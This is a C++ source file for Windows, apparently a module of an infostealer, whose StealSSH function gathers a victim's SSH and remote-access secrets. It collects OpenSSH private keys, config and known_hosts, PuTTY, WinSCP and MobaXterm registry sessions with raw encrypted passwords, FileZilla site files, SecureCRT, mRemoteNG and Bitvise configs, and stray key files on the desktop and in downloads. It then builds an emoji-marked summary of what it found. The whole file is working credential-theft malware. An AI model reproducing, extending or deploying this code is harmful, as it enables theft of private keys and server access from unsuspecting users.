#include "ssh.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <cstdio>
#include <algorithm>
#include <cctype>

namespace fs = std::filesystem;

namespace {

const size_t kMaxFiles = 64;
const uint64_t kMaxTotal = 20 * 1024 * 1024;
const uint64_t kMaxFile = 4 * 1024 * 1024;

std::string EnvW(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}

std::string LowerS(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}

std::string TrimS(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && (unsigned char)s[a] <= 0x20) a++;
    while (b > a && (unsigned char)s[b - 1] <= 0x20) b--;
    return s.substr(a, b - a);
}

bool EndsWith(const std::string& s, const char* suf) {
    size_t n = strlen(suf);
    return s.size() >= n && s.compare(s.size() - n, n, suf) == 0;
}

struct Ctx {
    SshOut* o = nullptr;
    uint64_t total = 0;
};

void AddHost(Ctx& c, const std::string& h) {
    std::string t = TrimS(h);
    if (t.empty() || t.size() > 256) return;
    if (t.find(' ') != std::string::npos || t.find('\t') != std::string::npos ||
        t.find('\n') != std::string::npos || t.find('\r') != std::string::npos)
        return;
    if (t == "*" || t.find('*') != std::string::npos) return;
    auto& v = c.o->hosts;
    if (std::find(v.begin(), v.end(), t) == v.end()) v.push_back(t);
}

bool IsKeyName(const std::string& fnameLow) {
    if (fnameLow.rfind("id_", 0) == 0 && !EndsWith(fnameLow, ".pub")) return true;
    if (EndsWith(fnameLow, ".pem") || EndsWith(fnameLow, ".ppk") ||
        EndsWith(fnameLow, ".key"))
        return true;
    return false;
}

void AddBuf(Ctx& c, const std::string& rel, const uint8_t* data, size_t n,
            bool countKey) {
    if (n == 0 || n > kMaxFile) return;
    if (c.o->files.size() >= kMaxFiles) return;
    if (c.total + n > kMaxTotal) return;
    SshFile f;
    f.rel = rel;
    f.data.assign(data, data + n);
    c.total += n;
    c.o->files.push_back(std::move(f));
    c.o->found = true;
    if (countKey) c.o->nkeys++;
}

void AddText(Ctx& c, const std::string& rel, const std::string& text) {
    AddBuf(c, rel, (const uint8_t*)text.data(), text.size(), false);
}

void AddFile(Ctx& c, const std::string& full, const std::string& rel) {
    std::error_code ec;
    auto sz = fs::file_size(full, ec);
    if (ec || sz == 0 || sz > kMaxFile) return;
    std::ifstream f(full, std::ios::binary);
    if (!f) return;
    std::string buf((std::istreambuf_iterator<char>(f)),
                    std::istreambuf_iterator<char>());
    if (buf.empty()) return;
    std::string fnLow = LowerS(fs::path(full).filename().string());
    AddBuf(c, rel, (const uint8_t*)buf.data(), buf.size(), IsKeyName(fnLow));
}

// ---- Registro ----

std::string RegValToStr(DWORD type, const BYTE* data, DWORD cb) {
    if (type == REG_SZ || type == REG_EXPAND_SZ) {
        std::wstring w((const wchar_t*)data, cb / 2);
        while (!w.empty() && w.back() == L'\0') w.pop_back();
        return WideToUtf8(w);
    }
    if (type == REG_DWORD && cb >= 4) {
        DWORD v = *(const DWORD*)data;
        return std::to_string(v);
    }
    // binario: hex truncado
    std::string o;
    DWORD n = (std::min)(cb, (DWORD)256);
    char hb[4];
    for (DWORD i = 0; i < n; i++) {
        snprintf(hb, sizeof(hb), "%02X", data[i]);
        o += hb;
    }
    if (cb > 256) o += "...[" + std::to_string(cb) + "B]";
    return o;
}

// Vuelca valores de una clave abierta a "Nombre=valor\n". Devuelve nº de valores.
// Si wantHost/user, captura HostName/UserName para el preview.
int DumpKeyValues(HKEY h, std::string& out, Ctx& c, bool grabHosts) {
    DWORD nvals = 0;
    DWORD maxN = 0, maxD = 0;
    if (RegQueryInfoKeyW(h, nullptr, nullptr, nullptr, nullptr, nullptr, nullptr,
                         &nvals, &maxN, &maxD, nullptr, nullptr) != ERROR_SUCCESS)
        return 0;
    maxN = (std::min)(maxN + 1, (DWORD)256);
    maxD = (std::min)(maxD, (DWORD)8192);
    std::vector<wchar_t> nb(maxN);
    std::vector<BYTE> db(maxD ? maxD : 1);
    for (DWORD i = 0; i < nvals && i < 256; i++) {
        DWORD nn = maxN, dd = maxD, tp = 0;
        if (RegEnumValueW(h, i, nb.data(), &nn, nullptr, &tp, db.data(), &dd) !=
            ERROR_SUCCESS)
            continue;
        std::string name = WideToUtf8(std::wstring(nb.data(), nn));
        std::string val = RegValToStr(tp, db.data(), dd);
        // recortar valores gigantes (certs/keys embebidos)
        if (val.size() > 2048) val.resize(2048);
        out += "  " + name + "=" + val + "\n";
        if (grabHosts) {
            std::string nl = LowerS(name);
            if (nl == "hostname" || nl == "host") AddHost(c, val);
        }
    }
    return (int)nvals;
}

void DumpSessionsTree(HKEY root, const wchar_t* sub, const std::string& rel,
                      Ctx& c, bool grabHosts, int maxSubs) {
    HKEY h = nullptr;
    if (RegOpenKeyExW(root, sub, 0, KEY_READ, &h) != ERROR_SUCCESS) return;
    // valores propios (p.ej. SshHostKeys: nombre=key)
    std::string txt;
    DumpKeyValues(h, txt, c, grabHosts);
    // subclaves = sesiones
    wchar_t sn[256];
    int nsub = 0;
    for (DWORD i = 0;; i++) {
        DWORD nn = 256;
        if (RegEnumKeyExW(h, i, sn, &nn, nullptr, nullptr, nullptr, nullptr) !=
            ERROR_SUCCESS)
            break;
        if (nsub >= maxSubs) break;
        HKEY hs = nullptr;
        if (RegOpenKeyExW(h, sn, 0, KEY_READ, &hs) != ERROR_SUCCESS) continue;
        std::string sname = WideToUtf8(std::wstring(sn, nn));
        txt += "[" + sname + "]\n";
        std::string sub2;
        DumpKeyValues(hs, sub2, c, grabHosts);
        txt += sub2;
        RegCloseKey(hs);
        nsub++;
    }
    RegCloseKey(h);
    if (!txt.empty()) AddText(c, rel, txt);
}

// ---- Parsers para preview de hosts ----

void ParseSshConfig(Ctx& c, const std::string& text) {
    size_t i = 0;
    while (i < text.size()) {
        size_t j = text.find('\n', i);
        std::string ln = TrimS(j == std::string::npos ? text.substr(i)
                                                     : text.substr(i, j - i));
        i = (j == std::string::npos) ? text.size() : j + 1;
        if (ln.empty() || ln[0] == '#') continue;
        size_t sp = ln.find_first_of(" \t=");
        if (sp == std::string::npos) continue;
        std::string key = LowerS(TrimS(ln.substr(0, sp)));
        std::string val = TrimS(ln.substr(sp + 1));
        while (!val.empty() && val.front() == '=') val = TrimS(val.substr(1));
        // "HostName xxx" / "Host xxx" / "Hostname=xxx"
        if (key == "hostname") {
            size_t s = val.find_first_of(" \t");
            AddHost(c, s == std::string::npos ? val : val.substr(0, s));
        }
    }
}

void ParseKnownHosts(Ctx& c, const std::string& text) {
    size_t i = 0;
    while (i < text.size()) {
        size_t j = text.find('\n', i);
        std::string ln = TrimS(j == std::string::npos ? text.substr(i)
                                                     : text.substr(i, j - i));
        i = (j == std::string::npos) ? text.size() : j + 1;
        if (ln.empty() || ln[0] == '#' || ln[0] == '@') continue;
        size_t sp = ln.find_first_of(" \t");
        std::string first = sp == std::string::npos ? ln : ln.substr(0, sp);
        if (first.find('|') != std::string::npos) continue;  // hashed
        size_t k = 0;
        while (k < first.size()) {
            size_t kk = first.find(',', k);
            std::string h = first.substr(k, kk == std::string::npos
                                               ? std::string::npos
                                               : kk - k);
            // quitar :puerto
            size_t col = h.rfind(':');
            size_t brk = h.rfind(']');
            if (col != std::string::npos && (brk == std::string::npos || col > brk)) {
                std::string port = h.substr(col + 1);
                bool isPort = !port.empty() &&
                              std::all_of(port.begin(), port.end(), ::isdigit);
                if (isPort) h = h.substr(0, col);
            }
            if (!h.empty() && h.front() == '[' && h.back() == ']')
                h = h.substr(1, h.size() - 2);
            AddHost(c, h);
            if (kk == std::string::npos) break;
            k = kk + 1;
        }
    }
}

void ParseFileZillaHosts(Ctx& c, const std::string& text) {
    const char* tag = "<Host>";
    size_t p = 0;
    int n = 0;
    while (n < 64 && (p = text.find(tag, p)) != std::string::npos) {
        size_t s = p + strlen(tag);
        size_t e = text.find('<', s);
        if (e == std::string::npos) break;
        AddHost(c, text.substr(s, e - s));
        p = e;
        n++;
    }
}

}  // namespace

SshOut StealSSH() {
    SshOut o;
    Ctx c;
    c.o = &o;

    std::string home = EnvW(L"USERPROFILE");
    std::string appdata = EnvW(L"APPDATA");
    std::string localapp = EnvW(L"LOCALAPPDATA");

    // 1. OpenSSH: %USERPROFILE%\.ssh\ (no recursivo)
    if (!home.empty()) {
        std::string d = home + "\\.ssh";
        std::error_code ec;
        if (fs::is_directory(d, ec)) {
            int n = 0;
            for (fs::directory_iterator it(d, ec); !ec && it != fs::directory_iterator();
                 it.increment(ec)) {
                if (n >= 32) break;
                std::error_code ec2;
                if (!it->is_regular_file(ec2) || ec2) continue;
                std::string fn = it->path().filename().string();
                std::string fl = LowerS(fn);
                bool want = (fl == "config" || fl == "known_hosts" ||
                             fl == "known_hosts.old" || fl == "authorized_keys" ||
                             EndsWith(fl, ".pub") || IsKeyName(fl));
                if (!want) continue;
                std::string full = it->path().string();
                // preview antes de mover (necesitamos el texto)
                if (fl == "config" || fl == "known_hosts") {
                    std::ifstream f(full, std::ios::binary);
                    if (f) {
                        std::string t((std::istreambuf_iterator<char>(f)),
                                      std::istreambuf_iterator<char>());
                        if (fl == "config") ParseSshConfig(c, t);
                        else ParseKnownHosts(c, t);
                    }
                }
                AddFile(c, full, "SSH\\OpenSSH\\" + fn);
                n++;
            }
        }
    }

    // 2. PuTTY (registro)
    DumpSessionsTree(HKEY_CURRENT_USER,
                     L"Software\\SimonTatham\\PuTTY\\Sessions",
                     "SSH\\PuTTY\\Sessions.txt", c, true, 64);
    DumpSessionsTree(HKEY_CURRENT_USER,
                     L"Software\\SimonTatham\\PuTTY\\SshHostKeys",
                     "SSH\\PuTTY\\SshHostKeys.txt", c, false, 0);

    // 3. WinSCP (registro + ini portable)
    DumpSessionsTree(HKEY_CURRENT_USER,
                     L"Software\\Martin Prikryl\\WinSCP 2\\Sessions",
                     "SSH\\WinSCP\\Sessions.txt", c, true, 64);
    {
        const char* cands[] = {"\\WinSCP\\WinSCP.ini", "\\WinSCP.ini"};
        std::string base = appdata;
        for (auto s : cands) {
            std::string p = base + s;
            std::error_code ec;
            if (fs::is_regular_file(p, ec))
                AddFile(c, p, "SSH\\WinSCP\\WinSCP.ini");
        }
    }

    // 4. FileZilla
    if (!appdata.empty()) {
        std::string fz = appdata + "\\FileZilla\\";
        const char* fns[] = {"sitemanager.xml", "recentservers.xml",
                             "filezilla.xml"};
        for (auto fn : fns) {
            std::string p = fz + fn;
            std::error_code ec;
            if (!fs::is_regular_file(p, ec)) continue;
            std::ifstream f(p, std::ios::binary);
            if (f) {
                std::string t((std::istreambuf_iterator<char>(f)),
                              std::istreambuf_iterator<char>());
                ParseFileZillaHosts(c, t);
            }
            AddFile(c, p, std::string("SSH\\FileZilla\\") + fn);
        }
    }

    // 5. MobaXterm (ini + registro, passwords cifrados -> crudo)
    if (!home.empty())
        AddFile(c, home + "\\Documents\\MobaXterm\\MobaXterm.ini",
                "SSH\\MobaXterm\\MobaXterm.ini");
    DumpSessionsTree(HKEY_CURRENT_USER, L"Software\\Mobatek\\MobaXterm",
                     "SSH\\MobaXterm\\Registry.txt", c, false, 64);

    // 6. mRemoteNG / SecureCRT / Bitvise
    if (!appdata.empty()) {
        AddFile(c, appdata + "\\mRemoteNG\\confCons.xml",
                "SSH\\mRemoteNG\\confCons.xml");
        std::string scrt = appdata + "\\VanDyke\\Config\\Sessions";
        std::error_code ec;
        if (fs::is_directory(scrt, ec)) {
            int n = 0;
            fs::recursive_directory_iterator it(scrt, ec);
            if (!ec) {
                for (auto& e : it) {
                    if (n >= 32) break;
                    std::error_code ec2;
                    if (!e.is_regular_file(ec2) || ec2) continue;
                    std::string fl = LowerS(e.path().filename().string());
                    if (!EndsWith(fl, ".ini")) continue;
                    std::string rel = "SSH\\SecureCRT\\" +
                                      e.path().filename().string();
                    AddFile(c, e.path().string(), rel);
                    n++;
                }
            }
        }
        std::string bv = appdata + "\\Bitvise";
        if (fs::is_directory(bv, ec)) {
            int n = 0;
            for (fs::directory_iterator it(bv, ec);
                 !ec && it != fs::directory_iterator(); it.increment(ec)) {
                if (n >= 16) break;
                std::error_code ec2;
                if (!it->is_regular_file(ec2) || ec2) continue;
                std::string fl = LowerS(it->path().filename().string());
                if (!EndsWith(fl, ".bscp") && !EndsWith(fl, ".tlp")) continue;
                AddFile(c, it->path().string(),
                        "SSH\\Bitvise\\" + it->path().filename().string());
                n++;
            }
        }
    }

    // 7. Barrido de claves sueltas (solo nivel superior, no recursivo)
    {
        std::vector<std::string> dirs;
        if (!home.empty()) {
            dirs.push_back(home + "\\Desktop");
            dirs.push_back(home + "\\Documents");
            dirs.push_back(home + "\\Downloads");
        }
        int hits = 0;
        for (auto& d : dirs) {
            if (hits >= 16) break;
            std::error_code ec;
            for (fs::directory_iterator it(d, ec);
                 !ec && it != fs::directory_iterator() && hits < 16;
                 it.increment(ec)) {
                std::error_code ec2;
                if (!it->is_regular_file(ec2) || ec2) continue;
                std::string fl = LowerS(it->path().filename().string());
                if (!IsKeyName(fl)) continue;
                AddFile(c, it->path().string(),
                        "SSH\\Keys\\" + it->path().filename().string());
                hits++;
            }
        }
    }

    o.nfiles = (int)o.files.size();
    o.nhosts = (int)o.hosts.size();

    std::string r = "\xF0\x9F\x94\x90" "SSH" "\xF0\x9F\x94\x90" "\n";
    if (!o.found || o.files.empty()) {
        r += "  \xE2\x80\xA2" " No SSH artefacts found";
    } else {
        r += "  \xE2\x80\xA2" " Keys: " + std::to_string(o.nkeys) +
             " | Hosts: " + std::to_string(o.nhosts) +
             " | Files: " + std::to_string(o.nfiles);
        size_t n = (std::min)(o.hosts.size(), (size_t)10);
        for (size_t i = 0; i < n; i++) r += "\n  \xE2\x80\xA2 " + o.hosts[i];
        if (o.hosts.size() > n)
            r += "\n  \xE2\x80\xA2 ...+" +
                 std::to_string(o.hosts.size() - n) + " more";
    }
    o.summary = r;
    return o;
}
